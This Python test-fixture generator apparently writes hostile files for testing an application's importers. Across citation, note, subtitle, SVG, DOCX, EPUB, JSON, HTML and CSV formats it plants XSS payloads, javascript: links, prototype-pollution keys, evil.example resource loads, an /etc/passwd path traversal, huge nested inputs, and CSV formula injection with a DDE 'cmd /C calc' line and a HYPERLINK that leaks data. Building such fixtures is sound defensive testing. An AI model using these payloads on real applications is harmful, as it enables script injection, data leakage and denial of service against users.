"""Hostile files for every importer (used by t95): markup meant to run, links meant to load, prototype keys and
malformed or enormous structure. make(out) writes them into the folder out."""
import json, zipfile, io, os

def make(OUT):
    os.makedirs(OUT, exist_ok=True)
    PW = 'window.PWN=(window.PWN||0)+1'
    X = [f'"><img src=x onerror="{PW}">', f'<svg onload="{PW}">', f'javascript:{PW}', f'<script>{PW}</script>', f'</textarea><iframe srcdoc="<script>{PW}</script>">', "{{constructor.constructor('" + PW + "')()}}", '<a href="https://evil.example/x">click</a>', '<img src="https://evil.example/px.png">', '‮RTL', '__proto__']
    H = ' '.join(X)
    def w(name, data, mode='w'):
        with open(os.path.join(OUT, name), mode + ('b' if isinstance(data, bytes) else ''), **({} if isinstance(data, bytes) else {'encoding': 'utf-8'})) as f: f.write(data)
    # citations
    w('evil.bib', '\n'.join([f'@article{{k{i}, title = {{{x}}}, author = {{{x} and Doe, {x}}}, journal = {{{x}}}, year = {{2001}}, url = {{javascript:{PW}}}, doi = {{10.1/{x}}}}}' for i, x in enumerate(X)])
      + '\n@string{a = "b" # a # a}\n@article{deep, title={' + '{' * 3000 + 'x' + '}' * 3000 + '}}\n@article{open, title={never closed\n' + '@misc{' * 2000)
    w('evil.ris', '\n'.join([f'TY  - JOUR\nTI  - {x}\nAU  - {x}\nT2  - {x}\nUR  - javascript:{PW}\nDO  - {x}\nPY  - 2001\nER  - ' for x in X]) + '\nTY  - BOOK\n' + 'AU  - x\n' * 20000)
    csl = [{'id': x, 'type': 'article-journal', 'title': x, 'author': [{'family': x, 'given': x}], 'container-title': x, 'URL': f'javascript:{PW}', 'DOI': x, 'issued': {'date-parts': [[x]]}, '__proto__': {'polluted': 1}, 'constructor': {'prototype': {'polluted': 1}}} for x in X]
    csl += [{'type': 'book', 'title': {'nested': [1, 2]}, 'author': 'not a list'}, {'type': None}, 'string item', 42, None, {'title': 'x' * 300000}]
    w('evil.json', json.dumps(csl).replace('"__proto__": {"polluted": 1}', '"__proto__": {"polluted": 1}'))
    w('deep.json', '[' * 100000 + ']' * 100000)
    w('garbage.bib', bytes(range(256)) * 400)
    # notes
    w('evil.md', f'---\ntitle: "{X[0]}"\ntags: [{X[1]}, __proto__]\n__proto__: {{polluted: 1}}\nconstructor: x\ndate: {X[2]}\n---\n# {X[3]}\n\n[link](javascript:{PW}) [[{X[0]}]] ![img](https://evil.example/i.png)\n\n<img src=x onerror="{PW}">\n\n{H}\n' + '> ' * 5000 + 'deep\n')
    w('notecards.md', '\n\n'.join(f'## {x}\n{x}\nsource: {x}\n#{x}' for x in X))
    # transcripts
    w('evil.srt', '\n\n'.join(f'{i}\n00:00:0{i % 10},000 --> 00:00:0{i % 10},500\n{x}' for i, x in enumerate(X)) + '\n\n99\n99:99:99,999 --> xx\n' + '\n'.join('1\n00:00:00,000 --> 00:00:01,000\nline' for _ in range(5000)))
    w('evil.vtt', 'WEBVTT\n\n' + '\n\n'.join(f'00:00:0{i % 10}.000 --> 00:00:0{i % 10}.500\n<v {x}>{x}' for i, x in enumerate(X)))
    # fountain
    w('evil.fountain', f'Title: {X[0]}\nAuthor: {X[1]}\n\nINT. {X[2]} - DAY\n\n{X[3]}\n\nBOB\n{X[0]}\n\n' * 50)
    # svg figure
    w('evil.svg', f'<svg xmlns="http://www.w3.org/2000/svg" xmlns:xlink="http://www.w3.org/1999/xlink" onload="{PW}" width="10" height="10"><script>{PW}</script><image href="https://evil.example/i.png"/><use xlink:href="https://evil.example/s.svg#a"/><foreignObject><iframe xmlns="http://www.w3.org/1999/xhtml" src="javascript:{PW}"></iframe></foreignObject><a href="javascript:{PW}"><text>x</text></a><style>@import url(https://evil.example/c.css);</style></svg>')
    # docx: hyperlinks, an external image, payload text, comments
    def docx(name, body, extra_rels='', comments=None):
        b = io.BytesIO(); z = zipfile.ZipFile(b, 'w')
        z.writestr('[Content_Types].xml', '<?xml version="1.0"?><Types xmlns="http://schemas.openxmlformats.org/package/2006/content-types"><Default Extension="rels" ContentType="application/vnd.openxmlformats-package.relationships+xml"/><Default Extension="xml" ContentType="application/xml"/><Override PartName="/word/document.xml" ContentType="application/vnd.openxmlformats-officedocument.wordprocessingml.document.main+xml"/>' + ('<Override PartName="/word/comments.xml" ContentType="application/vnd.openxmlformats-officedocument.wordprocessingml.comments+xml"/>' if comments else '') + '</Types>')
        z.writestr('_rels/.rels', '<?xml version="1.0"?><Relationships xmlns="http://schemas.openxmlformats.org/package/2006/relationships"><Relationship Id="rId1" Type="http://schemas.openxmlformats.org/officeDocument/2006/relationships/officeDocument" Target="word/document.xml"/></Relationships>')
        z.writestr('word/_rels/document.xml.rels', '<?xml version="1.0"?><Relationships xmlns="http://schemas.openxmlformats.org/package/2006/relationships"><Relationship Id="rL" Type="http://schemas.openxmlformats.org/officeDocument/2006/relationships/hyperlink" Target="javascript:' + PW + '" TargetMode="External"/><Relationship Id="rI" Type="http://schemas.openxmlformats.org/officeDocument/2006/relationships/image" Target="https://evil.example/i.png" TargetMode="External"/>' + ('<Relationship Id="rC" Type="http://schemas.openxmlformats.org/officeDocument/2006/relationships/comments" Target="comments.xml"/>' if comments else '') + extra_rels + '</Relationships>')
        z.writestr('word/document.xml', '<?xml version="1.0"?><w:document xmlns:w="http://schemas.openxmlformats.org/wordprocessingml/2006/main" xmlns:r="http://schemas.openxmlformats.org/officeDocument/2006/relationships" xmlns:wp="http://schemas.openxmlformats.org/drawingml/2006/wordprocessingDrawing" xmlns:a="http://schemas.openxmlformats.org/drawingml/2006/main" xmlns:pic="http://schemas.openxmlformats.org/drawingml/2006/picture"><w:body>' + body + '</w:body></w:document>')
        if comments: z.writestr('word/comments.xml', '<?xml version="1.0"?><w:comments xmlns:w="http://schemas.openxmlformats.org/wordprocessingml/2006/main">' + comments + '</w:comments>')
        z.close(); w(name, b.getvalue())
    from xml.sax.saxutils import escape as xe
    paras = ''.join(f'<w:p><w:pPr><w:pStyle w:val="Heading1"/></w:pPr><w:r><w:t>{xe(x)}</w:t></w:r></w:p><w:p><w:hyperlink r:id="rL"><w:r><w:t>{xe(x)}</w:t></w:r></w:hyperlink><w:commentRangeStart w:id="1"/><w:r><w:t>commented</w:t></w:r><w:commentRangeEnd w:id="1"/></w:p>' for x in X)
    img = '<w:p><w:r><w:drawing><wp:inline><wp:docPr id="1" name="p" descr="' + xe(X[0]) + '"/><a:graphic><a:graphicData uri="http://schemas.openxmlformats.org/drawingml/2006/picture"><pic:pic><pic:blipFill><a:blip r:link="rI"/></pic:blipFill></pic:pic></a:graphicData></a:graphic></wp:inline></w:drawing></w:r></w:p>'
    cm = ''.join(f'<w:comment w:id="1" w:author="{xe(x)}" w:initials="{xe(x)}"><w:p><w:r><w:t>{xe(x)}</w:t></w:r></w:p></w:comment>' for x in X)
    docx('evil.docx', paras + img, comments=cm)
    w('garbage.docx', b'PK\x03\x04' + os.urandom(4000))
    # epub
    def epub(name):
        b = io.BytesIO(); z = zipfile.ZipFile(b, 'w')
        z.writestr('mimetype', 'application/epub+zip')
        z.writestr('META-INF/container.xml', '<?xml version="1.0"?><container version="1.0" xmlns="urn:oasis:names:tc:opendocument:xmlns:container"><rootfiles><rootfile full-path="OEBPS/c.opf" media-type="application/oebps-package+xml"/></rootfiles></container>')
        z.writestr('OEBPS/c.opf', f'<?xml version="1.0"?><package xmlns="http://www.idpf.org/2007/opf" version="3.0"><metadata xmlns:dc="http://purl.org/dc/elements/1.1/"><dc:title>{xe(X[0])}</dc:title><dc:creator>{xe(X[1])}</dc:creator><dc:identifier>{xe(X[2])}</dc:identifier></metadata><manifest><item id="a" href="a.xhtml" media-type="application/xhtml+xml"/><item id="s" href="https://evil.example/s.css" media-type="text/css"/><item id="t" href="../../../../etc/passwd" media-type="application/xhtml+xml"/></manifest><spine><itemref idref="a"/><itemref idref="t"/><itemref idref="missing"/></spine></package>')
        z.writestr('OEBPS/a.xhtml', f'<?xml version="1.0"?><html xmlns="http://www.w3.org/1999/xhtml"><head><title>{xe(X[0])}</title><link rel="stylesheet" href="https://evil.example/s.css"/><script>{PW}</script><meta http-equiv="refresh" content="0;url=https://evil.example/"/></head><body onload="{PW}"><h1>{xe(X[0])}</h1><p>{xe(H)}</p><img src="https://evil.example/i.png" onerror="{PW}"/><a href="javascript:{PW}">x</a><iframe src="https://evil.example/f"></iframe><svg xmlns="http://www.w3.org/2000/svg"><script>{PW}</script></svg><form action="https://evil.example/"><input name="q"/></form><p style="background:url(https://evil.example/bg.png)">styled</p></body></html>')
        z.close(); w(name, b.getvalue())
    epub('evil.epub')
    # zotero and library
    w('zotero.json', json.dumps([{'key': x, 'itemType': 'journalArticle', 'title': x, 'creators': [{'lastName': x, 'firstName': x}], 'url': f'javascript:{PW}', 'collections': [x], 'tags': [{'tag': x}], 'notes': [x], '__proto__': {'polluted': 1}} for x in X]))
    w('library.json', json.dumps({'app': 'Anabasis', 'library': [{'id': x, 'csl': {'title': x, 'URL': f'javascript:{PW}', 'author': [{'family': x}]}, 'tags': [x], 'notes': x} for x in X], '__proto__': {'polluted': 1}}))
    # a returned review (json) and a copy to check (html)
    w('review.json', json.dumps({'app': 'Anabasis review', 'id': X[0], 'docId': X[1], 'title': X[2], 'mode': X[3], 'reviewer': X[4], 'ops': [{'type': t, 'k': X[i % 5], 'text': x, 'with': x, 'quote': 'Cyrus gathered', 'b': 0, 'a': 0, 'z': 5, 'at': x} for i, x in enumerate(X) for t in ('comment', 'change', 'mark')] + [None, 'str', {'type': 'comment', 'b': 'x', 'a': -5, 'z': 1e308}]}))
    w('review-old.json', json.dumps({'app': 'Anabasis', 'kind': 'review', 'doc': X[0], 'ops': [{'type': 'comment', 'text': x, 'author': x, 'anchor': x, 'quote': x} for x in X] + [{'type': 'insert', 'text': X[0], 'at': 99999999}, {'type': 'zzz'}, None, 'str'], 'reviewer': X[1], 'msg': X[2], '__proto__': {'polluted': 1}}))
    w('copy.html', f'<!doctype html><html><head><meta name="anabasis-build" content="{xe(X[0])}"><script>{PW}</script></head><body onload="{PW}">{H}</body></html>')
    # a returned copy / project with garbage
    w('takeback.json', json.dumps({'app': 'Anabasis', 'format': 99, 'title': X[0], 'docs': [{'id': X[0], 'title': X[1], 'html': H}], 'notes': 'not a list', 'sources': [{'id': X[2], 'csl': X[3]}], '__proto__': {'polluted': 1}}))
    w('notjson.json', '{"app": "Anabasis", "docs": [' + '{"a":' * 50000)
    w('garbage.anabasis', b'SQLite format 3\x00' + os.urandom(8000))
    w('evil.csv', '\n'.join([','.join(['name', 'value', 'when'])] + [f'"{x.replace(chr(34), chr(34)*2)}",=1+1,{x[:20]}' for x in X] + ['=HYPERLINK("https://evil.example/?"&A1),@SUM(1),+cmd|\' /C calc\'!A0']))
    return sorted(os.listdir(OUT))
